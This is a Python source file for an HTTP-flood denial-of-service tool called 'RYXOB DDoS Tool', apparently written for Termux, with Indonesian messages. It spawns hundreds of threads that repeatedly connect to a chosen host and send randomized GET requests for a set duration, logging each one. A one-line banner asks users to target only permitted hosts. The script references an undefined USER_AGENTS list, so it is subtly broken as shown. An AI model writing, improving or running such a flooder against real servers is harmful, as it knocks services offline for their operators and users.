import os
import sys
import socket
import threading
import random
import time
import argparse
import logging
from colorama import Fore, Style, init
from datetime import datetime

# Inisialisasi colorama untuk warna di Termux
init(autoreset=True)

# ==============================
# [ CONFIGURATION ]
# ==============================
LOG_FILE = "ddos_attack.log"
LOG_SIZE = 1024 * 1024 * 5  # 5MB
LOG_BACKUPS = 3
LOG_FORMAT = "[%(asctime)s] [%(levelname)s] [%(threadName)s] %(message)s"
logging.basicConfig(
    level=logging.INFO,
    format=LOG_FORMAT,
    handlers=[
        logging.FileHandler(LOG_FILE),
        logging.StreamHandler(sys.stdout)
    ]
)

# ==============================
# [ GUI & INTERFACE ]
# ==============================
def show_banner():
    print(Fore.GREEN + r"""
  _____   _____   _____   _____   _____   _____   _____   _____  
 |  ___| |  ___| |  ___| |  ___| |  ___| |  ___| |  ___| |  ___| 
 | |     | |     | |     | |     | |     | |     | |     | |     
 | |     | |     | |     | |     | |     | |     | |     | |     
 | |     | |     | |     | |     | |     | |     | |     | |     
 | |     | |     | |     | |     | |     | |     | |     | |     
 |_|     |_|     |_|     |_|     |_|     |_|     |_|     |_|     
    """)
    print(Fore.GREEN + "RYXOB DDoS Tool - Termux Edition")
    print(Fore.YELLOW + "Gunakan dengan bijak, hanya untuk target yang diizinkan!\n")

# ==============================
# [ UTILITY FUNCTIONS ]
# ==============================
def resolve_domain(target):
    try:
        if ':' in target:
            target, port = target.split(':')
            port = int(port)
        else:
            port = random.choice([80, 443, 8080, 8000, 5000])
        ip = socket.gethostbyname(target)
        return ip, port
    except Exception as e:
        logging.error(f"Resolusi domain gagal: {e}")
        sys.exit(1)

def generate_random_string(length=16):
    return ''.join(random.choices("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", k=length))

def create_attack_packet(target_ip, target_port):
    headers = f"GET /?{generate_random_string()} HTTP/1.1\r\n"
    headers += f"Host: {target_ip}\r\n"
    headers += f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
    headers += "Connection: keep-alive\r\n"
    headers += "Cache-Control: no-cache\r\n"
    headers += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    headers += "Accept-Language: en-US,en;q=0.5\r\n"
    headers += "DNT: 1\r\n"
    headers += "Upgrade-Insecure-Requests: 1\r\n"
    headers += "\r\n"
    return headers.encode()

# ==============================
# [ ATTACK ENGINE ]
# ==============================
def attack(target_ip, target_port, attack_duration):
    try:
        end_time = time.time() + attack_duration
        while time.time() < end_time:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target_ip, target_port))
            sock.send(create_attack_packet(target_ip, target_port))
            sock.close()
            logging.info(f"Sent packet to {target_ip}:{target_port}")
            print(Fore.CYAN + f"[+] Paket terkirim ke {target_ip}:{target_port}")
    except Exception as e:
        logging.error(f"Attack error: {e}", exc_info=True)
        print(Fore.RED + f"[-] Kesalahan: {e}")

# ==============================
# [ MAIN EXECUTION ]
# ==============================
def main():
    show_banner()
    
    parser = argparse.ArgumentParser(description="RYXOB DDoS Tool")
    parser.add_argument("-t", "--target", required=True, help="Target server address (domain:port)")
    parser.add_argument("-d", "--duration", type=int, help="Attack duration in seconds")
    parser.add_argument("-c", "--count", type=int, help="Number of threads")
    args = parser.parse_args()

    # Generate random values if not provided
    target = args.target
    duration = args.duration or random.randint(60, 300)
    thread_count = args.count or random.randint(100, 1000)
    
    # Resolve domain
    target_ip, target_port = resolve_domain(target)
    
    print(Fore.YELLOW + f"[i] Target IP: {target_ip}:{target_port}")
    print(Fore.YELLOW + f"[i] Durasi serangan: {duration} detik")
    print(Fore.YELLOW + f"[i] Jumlah thread: {thread_count}\n")
    
    # Start attack
    print(Fore.GREEN + "[*] Memulai serangan DDoS...")
    threads = []
    for i in range(thread_count):
        t = threading.Thread(target=attack, args=(target_ip, target_port, duration), name=f"Thread-{i+1}")
        t.daemon = True
        threads.append(t)
        t.start()
    
    # Real-time log monitoring
    print(Fore.WHITE + "[*] Menampilkan log secara real-time...")
    try:
        while True:
            time.sleep(1)
            with open(LOG_FILE, 'r') as f:
                lines = f.readlines()[-10:]  # Show last 10 lines
                for line in lines:
                    print(Fore.LIGHTBLUE_EX + line.strip())
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Serangan dihentikan secara manual")
        sys.exit(0)

if __name__ == "__main__":
    main()
